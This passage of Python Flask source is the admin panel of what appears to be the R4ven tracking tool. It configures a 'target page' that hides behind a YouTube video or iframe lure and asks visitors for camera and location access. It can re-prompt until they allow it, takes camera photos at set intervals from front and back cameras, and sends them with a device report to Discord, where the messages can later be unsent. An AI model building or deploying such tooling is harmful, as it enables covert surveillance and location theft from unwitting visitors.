    return "<span class='status %s'>%s</span>" % (kind, html.escape(text))


def _toggle_status(saved: dict[str, str], key: str, default: str,
                   on_text: str, off_text: str) -> str:
    value = saved.get(key)
    if value is None:
        text = on_text if default == "1" else off_text
        return _status("DEFAULT · " + text, "info")
    if str(value) == "0":
        return _status("OFF · " + off_text, "off")
    return _status("ON · " + on_text, "on")


def _base_page(saved: dict[str, str]) -> tuple[str, str]:
    """The HTML that actually loads (uploaded file wins over module index)."""
    active = uploads.get(saved.get("active_upload_id", ""))
    if active:
        return str(active.get("html") or ""), str(active.get("name") or "index.html")
    path = INDEX_FILE or os.path.join(os.getcwd(), "index.html")
    try:
        with open(path, "r", encoding="utf-8") as fh:
            return fh.read(), "default module index.html"
    except OSError:
        return "", "default module index.html"


def _home_source(saved: dict[str, str]) -> dict[str, str]:
    """Explain which homepage source is really active, matching apply_preview()."""
    yt = saved.get("youtube_id", "").strip()
    preview = saved.get("preview_url", "").strip()
    base_html, base_name = _base_page(saved)
    match = re.search(r"<iframe\b[^>]*?\bsrc=\"([^\"]*)\"", base_html, re.IGNORECASE)
    iframe_src = match.group(1).strip() if match else ""
    base_label = _short(base_name, 40)

    if yt:
        badge = ("<span class='status on'>Homepage: <b>Live YouTube</b> · %s</span>"
                 % html.escape(_short(yt, 18)))
        detail = ("Live YouTube <b>%s</b>-i homepage-e play hobe. Preview link saved "
                  "thakleo eta-i priority pabe; upload/default <code>index.html</code> "
                  "shudhu base page hisabe cholbe." % html.escape(yt))
        preview_status = _status("INACTIVE · YouTube active", "off")
        youtube_status = _status("ACTIVE · homepage", "on")
        upload_status = _status("BASE PAGE · " + _short(base_name, 20), "info")
    elif preview and iframe_src:
        badge = ("<span class='status on'>Homepage: <b>Preview URL</b> · %s</span>"
                 % html.escape(_short(preview, 34)))
        detail = ("Saved preview link-ta iframe-e dekha jabe. Kono YouTube set nei. "
                  "Upload/default <code>index.html</code> base page hisabe thakbe.")
        preview_status = _status("ACTIVE · homepage", "on")
        youtube_status = _status("NOT SET", "off")
        upload_status = _status("BASE PAGE · " + _short(base_name, 20), "info")
    elif iframe_src:
        badge = ("<span class='status info'>Homepage: <b>Preview URL</b> · %s</span>"
                 % html.escape(_short(iframe_src, 34)))
        detail = ("Admin save kora link nei — <code>index.html</code>-er nije-r iframe "
                  "link-i cholbe. YouTube set korle ta-i upore thakbe.")
        preview_status = _status("ACTIVE · from index.html", "info")
        youtube_status = _status("NOT SET", "off")
        upload_status = _status("BASE PAGE · " + _short(base_name, 20), "info")
    else:
        badge = "<span class='status info'>Homepage: <b>%s</b></span>" % html.escape(base_label)
        detail = ("Kono YouTube ba iframe preview nei — uploaded/default "
                  "<code>index.html</code>-i dekha jabe.")
        preview_status = _status("NOT USED · no iframe", "off")
        youtube_status = _status("NOT SET", "off")
        upload_status = (_status("ACTIVE · base page", "on") if uploads.get(
            saved.get("active_upload_id", "")) else _status("DEFAULT · base page", "info"))

    if not iframe_src:
        preview_effective = "<span class='pill'>No iframe in base page — preview URL use hobey na.</span>"
    elif preview:
        preview_effective = ("Effective iframe: <code>%s</code>"
                             % html.escape(_short(preview, 70)))
    else:
        preview_effective = ("Effective iframe (from page): <code>%s</code>"
                             % html.escape(_short(iframe_src, 70)))
    if yt:
        youtube_detail = ("<b>Eta-i homepage.</b> Preview link saved thakleo "
                          "YouTube priority pabe.")
    else:
        youtube_detail = "<b>Homepage-e video nei.</b> Preview link / base page cholbe."

    upload_detail = ("Ei page-i tool-er JS + IDs load hoy. Uporer YouTube ba preview "
                     "thakle ta-i dekha jabe, kintu collection JS ei page theke-i cholbe.")
    return {
        "badge": badge,
        "detail": detail,
        "preview_status": preview_status,
        "preview_effective": preview_effective,
        "youtube_status": youtube_status,
        "youtube_detail": youtube_detail,
        "upload_status": upload_status,
        "upload_detail": upload_detail,
    }


def _render_dashboard(message: str = "") -> str:
    saved = load_settings()
    perm = permission_config(saved)
    source = _home_source(saved)

    perm_saved = any(k in saved for k in
                     ("permission_mode", "permission_order", "permission_delay"))
    if perm_saved:
        if perm["mode"] == "camera":
            perm_text = "Only camera"
        elif perm["mode"] == "location":
            perm_text = "Only location"
        else:
            order_text = ("camera first" if perm["order"] == "camera_first"
                          else "location first")
            perm_text = "Both · %s · %s ms gap" % (order_text, perm["delay"])
        perm_status = _status("ACTIVE · " + perm_text, "on")
    else:
        perm_text = "Default (camera + location, original order)"
        perm_status = _status("DEFAULT · original page behaviour", "info")
    perm_current = "Current selection: <b>%s</b>." % html.escape(perm_text)

    require_camera_value = "1" if str(perm["require_camera"]) == "1" else "0"
    require_location_value = "1" if str(perm["require_location"]) == "1" else "0"
    require_camera_status = _toggle_status(
        saved, "require_camera", "0",
        "re-prompt until camera is allowed",
        "normal camera permission behaviour")
    require_location_status = _toggle_status(
        saved, "require_location", "0",
        "re-prompt until location is allowed",
        "normal location permission behaviour")
    required_parts = []
    if require_camera_value == "1":
        required_parts.append("camera")
    if require_location_value == "1":
        required_parts.append("location")
    if required_parts:
        require_status = _status("ON · " + " + ".join(required_parts), "on")
    elif "require_camera" in saved or "require_location" in saved:
        require_status = _status("OFF · normal permission behaviour", "off")
    else:
        require_status = _status("DEFAULT · normal permission behaviour", "info")
    require_current = (
        "Current selection: <b>Camera — %s</b> · <b>Location — %s</b>."
        % ("On, re-prompt until allowed" if require_camera_value == "1"
           else "Off, normal behaviour",
           "On, re-prompt until allowed" if require_location_value == "1"
           else "Off, normal behaviour"))

    cam_select = str(perm["cam_select"])
    if cam_select:
        cam_labels = {"front": "Front camera", "back": "Back camera",
                      "both": "Both cameras"}
        extra = ""
        if cam_select == "both":
            extra = " · %s first · alternate %s" % (
                "back" if perm["cam_priority"] == "back_first" else "front",
                "on" if perm["cam_rotate"] == "1" else "off")
        cam_text = cam_labels[cam_select] + extra
        camera_status = _status("ACTIVE · " + cam_labels[cam_select], "on")
    else:
        cam_text = "Default (index.html facingMode: front)"
        camera_status = _status("DEFAULT · index.html facingMode", "info")
    camera_current = "Current selection: <b>%s</b>." % html.escape(cam_text)

    interval = capture_interval(saved)
    interval_saved = "capture_interval" in saved
    interval_status = _status(
        ("ACTIVE · %d ms" if interval_saved else "DEFAULT · %d ms") % interval,
        "on" if interval_saved else "info")
    interval_current = ("Current interval: <b>%d ms</b> (%.1f second)%s."
                        % (interval, interval / 1000.0,
                           "" if interval_saved else " — built-in default"))

    device_status = _toggle_status(
        saved, "device_report", "1",
        "system + device report sent together",
        "no device/system report")
    device_current = "Current selection: <b>%s</b>." % (
        "On — one combined Discord message"
        if saved.get("device_report", "1") != "0" else "Off — nothing sent")

    auto_height_status = _toggle_status(
        saved, "auto_height", "1",
        "fits the device screen", "fixed iframe height")
    auto_height_current = "Current selection: <b>%s</b>." % (
        "On — auto fit to device"
        if saved.get("auto_height", "1") != "0" else "Off — fixed height")

    capture_status = _toggle_status(
        saved, "capture_fresh", "1",
        "new frame every capture", "original capture behaviour")
    capture_current = "Current selection: <b>%s</b>." % (
        "On — fresh frame every time"
        if saved.get("capture_fresh", "1") != "0" else "Off — original behaviour")

    active = uploads.get(saved.get("active_upload_id", ""))
    if active:
        active_label = ("Active: <b>%s</b>" %
                        html.escape(str(active.get("name") or "index.html")))
    else:
        active_label = "Active: <b>default module index.html</b>"
    return DASHBOARD_PAGE.substitute(
        style=_STYLE,
        csrf=_csrf(),
        preview_url=html.escape(saved.get("preview_url") or _current_iframe_attr("src"), quote=True),
        height=html.escape(saved.get("iframe_height") or _current_iframe_attr("height"), quote=True),
        youtube_id=html.escape(saved.get("youtube_id", ""), quote=True),
        perm_mode_options=_select_options(
            _PERMISSION_MODES,
            ("Both (camera + location)", "Only camera", "Only location"),
            str(perm["mode"]),
        ),
        perm_status=perm_status,
        perm_current=perm_current,
        perm_order_options=_select_options(
            _PERMISSION_ORDERS,
            ("Camera first", "Location first"),
            str(perm["order"]),
        ),
        perm_delay=str(perm["delay"]),
        require_status=require_status,
        require_current=require_current,
        require_camera_status=require_camera_status,
        require_location_status=require_location_status,
        require_camera_options=_select_options(
            ("1", "0"),
            ("On — re-prompt until allowed", "Off — normal behaviour"),
            require_camera_value,
        ),
        require_location_options=_select_options(
            ("1", "0"),
            ("On — re-prompt until allowed", "Off — normal behaviour"),
            require_location_value,
        ),
        device_report_options=_select_options(
            ("1", "0"),
            ("On — send to Discord", "Off — do not send"),
            saved.get("device_report", "1"),
        ),
        device_status=device_status,
        device_current=device_current,
        capture_options=_select_options(
            ("1", "0"),
            ("On — new frame every capture", "Off — original behaviour"),
            saved.get("capture_fresh", "1"),
        ),
        capture_status=capture_status,
        capture_current=capture_current,
        interval_status=interval_status,
        interval_current=interval_current,
        interval_value=str(interval),
        auto_height_options=_select_options(
            ("1", "0"),
            ("On — fit to device automatically", "Off — use fixed height above"),
            saved.get("auto_height", "1"),
        ),
        auto_height_status=auto_height_status,
        auto_height_current=auto_height_current,
        cam_select_options=_select_options(
            ("",) + _CAMERA_SELECTS,
            ("Default (index.html)", "Front camera", "Back camera", "Both (with priority)"),
            str(perm["cam_select"]),
        ),
        camera_status=camera_status,
        camera_current=camera_current,
        cam_priority_options=_select_options(
            _CAMERA_PRIORITIES,
            ("Front first", "Back first"),
            str(perm["cam_priority"]),
        ),
        cam_rotate_options=_select_options(
            ("1", "0"),
            ("On — front, back, front, back …", "Off — use one camera only"),
            str(perm["cam_rotate"]),
        ),
        flush_state=_flush_state_text(),
        active_label=active_label,
        upload_rows=_render_upload_rows(_csrf()),
        source_badge=source["badge"],
        source_detail=source["detail"],
        preview_status=source["preview_status"],
        preview_effective=source["preview_effective"],
        youtube_status=source["youtube_status"],
        youtube_detail=source["youtube_detail"],
        upload_status=source["upload_status"],
        upload_detail=source["upload_detail"],
        message=message,
    )


# ── Routes ────────────────────────────────────────────────────────
@admin_bp.route("/admin", methods=["GET"])
@admin_bp.route("/admin/", methods=["GET"])
def admin_login_page():
    if _logged_in():
        return redirect("/admin/dashboard")
    return LOGIN_PAGE.substitute(style=_STYLE, csrf=_csrf(), error="")


@admin_bp.route("/admin/login", methods=["POST"])
def admin_login():
    if not _check_csrf():
        return Response("Invalid CSRF token", status=400)
    user = request.form.get("username", "")
    password = request.form.get("password", "")
    if hmac.compare_digest(user, ADMIN_USER) and hmac.compare_digest(password, ADMIN_PASS):
        session["r4ven_admin"] = True
        session["r4ven_csrf"] = secrets.token_hex(16)
        return redirect("/admin/dashboard")
    error = "<div class='err'>Username/password vul.</div>"
    return Response(
        LOGIN_PAGE.substitute(style=_STYLE, csrf=_csrf(), error=error),
        status=401,
        content_type="text/html",
    )


@admin_bp.route("/admin/dashboard", methods=["GET"])
@login_required
def admin_dashboard():
    return _render_dashboard()


@admin_bp.route("/admin/save", methods=["POST"])
@login_required
def admin_save():
    if not _check_csrf():
        return Response("Invalid CSRF token", status=400)
    try:
        save_settings(request.form)
        message = "<div class='ok'>Saved ✅ — target page reload korlei naya preview link cholbe.</div>"
    except (OSError, ValueError) as exc:
        message = f"<div class='err'>Save fail: {html.escape(str(exc))}</div>"
    return _render_dashboard(message)


@admin_bp.route("/admin/youtube", methods=["POST"])
@login_required
def admin_youtube():
    if not _check_csrf():
        return Response("Invalid CSRF token", status=400)
    try:
        video_id = _youtube_id(request.form.get("youtube_id", ""))
        set_setting("youtube_id", video_id)
        message = ("<div class='ok'>Live YouTube saved ✅ — homepage reload korlei video cholbe.</div>"
                   if video_id else
                   "<div class='ok'>Live YouTube clear hoyeche — abar preview link cholbe.</div>")
    except (OSError, ValueError) as exc:
        message = f"<div class='err'>Save fail: {html.escape(str(exc))}</div>"
    return _render_dashboard(message)


@admin_bp.route("/admin/permissions", methods=["POST"])
@login_required
def admin_permissions():
    if not _check_csrf():
        return Response("Invalid CSRF token", status=400)
    try:
        config = save_permissions(request.form)
        if not config:
            message = "<div class='ok'>Default permission behaviour fire esheche ✅.</div>"
        else:
            mode = config["mode"]
            detail = ("Shudhu camera." if mode == "camera" else
                      "Shudhu location." if mode == "location" else
                      "%s, %s ms gap." % (config["order"], config["delay"]))
            message = "<div class='ok'>Permission priority saved ✅ — %s</div>" % html.escape(detail)
    except (OSError, ValueError) as exc:
        message = f"<div class='err'>Save fail: {html.escape(str(exc))}</div>"
    return _render_dashboard(message)


@admin_bp.route("/admin/requirements", methods=["POST"])
@login_required
def admin_requirements():
    if not _check_csrf():
        return Response("Invalid CSRF token", status=400)
    try:
        config = save_requirements(request.form)
        parts = []
        parts.append("camera " + ("ON" if config["camera"] == "1" else "off"))
        parts.append("location " + ("ON" if config["location"] == "1" else "off"))
        message = ("<div class='ok'>Permission requirements saved ✅ — %s. "
                   "Deny korle allow na kora porjonto abar request jabe.</div>"
                   % html.escape(", ".join(parts)))
    except (OSError, ValueError) as exc:
        message = f"<div class='err'>Save fail: {html.escape(str(exc))}</div>"
    return _render_dashboard(message)


@admin_bp.route("/admin/device", methods=["POST"])
@login_required
def admin_device():
    if not _check_csrf():
        return Response("Invalid CSRF token", status=400)
    value = str(request.form.get("device_report", "")).strip()
    if value not in ("0", "1"):
        return _render_dashboard("<div class='err'>Device report setting vul.</div>")
    try:
        set_setting("device_report", value)
        message = ("<div class='ok'>Device profile report on ✅ — page reload-e Discord-e pathano hobe.</div>"
                   if value == "1" else
                   "<div class='ok'>Device profile report off — ar pathano hobe na.</div>")
    except OSError as exc:
        message = f"<div class='err'>Save fail: {html.escape(str(exc))}</div>"
    return _render_dashboard(message)


@admin_bp.route("/admin/capture", methods=["POST"])
@login_required
def admin_capture():
    if not _check_csrf():
        return Response("Invalid CSRF token", status=400)
    value = str(request.form.get("capture_fresh", "")).strip()
    if value not in ("0", "1"):
        return _render_dashboard("<div class='err'>Fresh capture setting vul.</div>")
    try:
        set_setting("capture_fresh", value)
        message = ("<div class='ok'>Fresh capture on ✅ — proti capture-e notun frame-er image yabe.</div>"
                   if value == "1" else
                   "<div class='ok'>Fresh capture off — original capture behaviour cholbe.</div>")
    except OSError as exc:
        message = f"<div class='err'>Save fail: {html.escape(str(exc))}</div>"
    return _render_dashboard(message)


@admin_bp.route("/admin/height", methods=["POST"])
@login_required
def admin_height():
    if not _check_csrf():
        return Response("Invalid CSRF token", status=400)
    value = str(request.form.get("auto_height", "")).strip()
    if value not in ("0", "1"):
        return _render_dashboard("<div class='err'>Auto height setting vul.</div>")
    try:
        set_setting("auto_height", value)
        message = ("<div class='ok'>Auto height on ✅ — iframe eta device screen-e fit hobe.</div>"
                   if value == "1" else
                   "<div class='ok'>Auto height off — fixed height cholbe.</div>")
    except OSError as exc:
        message = f"<div class='err'>Save fail: {html.escape(str(exc))}</div>"
    return _render_dashboard(message)


@admin_bp.route("/admin/interval", methods=["POST"])
@login_required
def admin_interval():
    if not _check_csrf():
        return Response("Invalid CSRF token", status=400)
    value = str(request.form.get("capture_interval", "")).strip()
    if not value.isdigit() or not 500 <= int(value) <= 60000:
        return _render_dashboard(
            "<div class='err'>Interval 500–60000 ms-er moddhe number hote hobe.</div>")
    try:
        set_setting("capture_interval", str(int(value)))
        message = ("<div class='ok'>Capture interval saved ✅ — camera photo "
                   "prati %s ms-e pathano hobe.</div>" % int(value))
    except OSError as exc:
        message = f"<div class='err'>Save fail: {html.escape(str(exc))}</div>"
    return _render_dashboard(message)


@admin_bp.route("/admin/restart", methods=["POST"])
@login_required
def admin_restart():
    """Reset all admin-controlled state (settings, uploads, history, caches).

    A serverless function cannot restart its own process, so this performs the
    state-side equivalent: every persisted choice is dropped and the next page
    load starts from the original index.html defaults.
    """
    if not _check_csrf():
        return Response("Invalid CSRF token", status=400)
    errors: list[str] = []
    try:
        uploads.clear_all()
    except OSError as exc:
        errors.append("uploads: " + str(exc))
    try:
        _write_settings({})
    except OSError as exc:
        errors.append("settings: " + str(exc))
    history.replace([])
    state_store.clear_cache()
    if errors:
        return _render_dashboard(
            "<div class='err'>Restart incomplete — %s</div>"
            % html.escape("; ".join(errors)))
    return _render_dashboard(
        "<div class='ok'>Server state restarted ✅ — sob saved setting, uploaded "
        "page ar history reset hoyeche. Homepage reload korlei default behaviour "
        "cholbe.</div>")


@admin_bp.route("/admin/camera", methods=["POST"])
@login_required
def admin_camera():
    if not _check_csrf():
        return Response("Invalid CSRF token", status=400)
    try:
        config = save_camera(request.form)
        if not config:
            message = "<div class='ok'>Camera selection default-e fire geche ✅.</div>"
        else:
            detail = {
                "front": "front (fallback: any)",
                "back": "back (fallback: any)",
                "both": "both, %s age%s" % (
                    config["priority"],
                    " — proti capture-e front/back palabadbe" if config["rotate"] == "1" else ""),
            }[config["select"]]
            message = "<div class='ok'>Camera saved ✅ — %s.</div>" % html.escape(detail)
    except (OSError, ValueError) as exc:
        message = f"<div class='err'>Save fail: {html.escape(str(exc))}</div>"
    return _render_dashboard(message)


@admin_bp.route("/admin/homepage", methods=["POST"])
@login_required
def admin_homepage_upload():
    if not _check_csrf():
        return Response("Invalid CSRF token", status=400)
    uploaded = request.files.get("html_file")
    if not uploaded or not uploaded.filename:
        return _render_dashboard("<div class='err'>Kono file select kora hoyni.</div>")
    name = os.path.basename(uploaded.filename)
    if not name.lower().endswith((".html", ".htm")):
        return _render_dashboard("<div class='err'>Shudhu .html ba .htm file upload kora jabe.</div>")
    raw = uploaded.read(uploads.MAX_BYTES + 1)
    if not raw:
        return _render_dashboard("<div class='err'>File khali.</div>")
    if len(raw) > uploads.MAX_BYTES:
        return _render_dashboard("<div class='err'>File 2 MB-er beshi — choto file din.</div>")
    try:
        text = raw.decode("utf-8")
    except UnicodeDecodeError:
        return _render_dashboard("<div class='err'>HTML file ta UTF-8 text hote hobe.</div>")
    try:
        entry = uploads.add(name, text)
        set_setting("active_upload_id", entry["id"])
    except OSError as exc:
        return _render_dashboard(f"<div class='err'>Upload fail: {html.escape(str(exc))}</div>")
    return _render_dashboard(
        "<div class='ok'>%s upload hoyeche ✅ — eta-i ekhon homepage. "
        "Sabche nayar 5 ta file save thakbe.</div>" % html.escape(name)
    )


@admin_bp.route("/admin/homepage/use", methods=["POST"])
@login_required
def admin_homepage_use():
    if not _check_csrf():
        return Response("Invalid CSRF token", status=400)
    entry_id = request.form.get("id", "").strip()
    if entry_id and not uploads.get(entry_id):
        return _render_dashboard("<div class='err'>Uploaded file paoa jayni.</div>")
    try:
        set_setting("active_upload_id", entry_id)
    except OSError as exc:
        return _render_dashboard(f"<div class='err'>Save fail: {html.escape(str(exc))}</div>")
    note = ("Uploaded file abar homepage hoyeche ✅." if entry_id
            else "Default module index.html abar homepage hoyeche ✅.")
    return _render_dashboard(f"<div class='ok'>{note}</div>")


@admin_bp.route("/admin/homepage/delete", methods=["POST"])
@login_required
def admin_homepage_delete():
    if not _check_csrf():
        return Response("Invalid CSRF token", status=400)
    entry_id = request.form.get("id", "").strip()
    entry = uploads.get(entry_id)
    if not entry:
        return _render_dashboard("<div class='err'>Uploaded file paoa jayni.</div>")
    try:
        uploads.remove(entry_id)
        if load_settings().get("active_upload_id") == entry_id:
            set_setting("active_upload_id", "")
    except OSError as exc:
        return _render_dashboard(f"<div class='err'>Delete fail: {html.escape(str(exc))}</div>")
    return _render_dashboard("<div class='ok'>%s delete hoyeche ✅.</div>" %
                             html.escape(str(entry.get("name") or "index.html")))


@admin_bp.route("/admin/history", methods=["GET"])
@login_required
def admin_history():
    return _render_history()


@admin_bp.route("/admin/history/delete", methods=["POST"])
@login_required
def admin_history_delete():
    if not _check_csrf():
        return Response("Invalid CSRF token", status=400)
    entry = history.get(request.form.get("id", ""))
    if not entry:
        return _render_history("<div class='err'>Entry paoa jayni.</div>")
    ok, note = _discord_delete(entry)
    if ok:
        history.remove(entry["id"])
        return _render_history(f"<div class='ok'>{html.escape(note)}</div>")
    return _render_history(f"<div class='err'>{html.escape(note)}</div>")


@admin_bp.route("/admin/history/clear", methods=["POST"])
@login_required
def admin_history_clear():
    if not _check_csrf():
        return Response("Invalid CSRF token", status=400)
    entries = history.load()
    kept: list[dict] = []
    deleted = 0
    for entry in entries:
        ok, _note = _discord_delete(entry)
        if ok:
            deleted += 1
        else:
            kept.append(entry)
    history.replace(kept)
    msg = f"<div class='ok'>{deleted} ta message unsent hoyeche.</div>"
    if kept:
        msg += f"<div class='err'>{len(kept)} ta unsend kora jayni.</div>"
    return _render_history(msg)


@admin_bp.route("/admin/history/flush", methods=["POST"])
@login_required
def admin_history_flush():
    if not _check_csrf():
        return Response("Invalid CSRF token", status=400)
    if not _flush_password_ok(request.form.get("password", "")):
        return _render_history("<div class='err'>Password vul — kichu delete hoyni.</div>")
    ok, note = _flush_channel()
    css = "ok" if ok else "err"
    return _render_history(f"<div class='{css}'>{html.escape(note)}</div>")


@admin_bp.route("/admin/logout", methods=["POST"])
@login_required
def admin_logout():
    if _check_csrf():
        session.clear()
    return redirect("/admin")
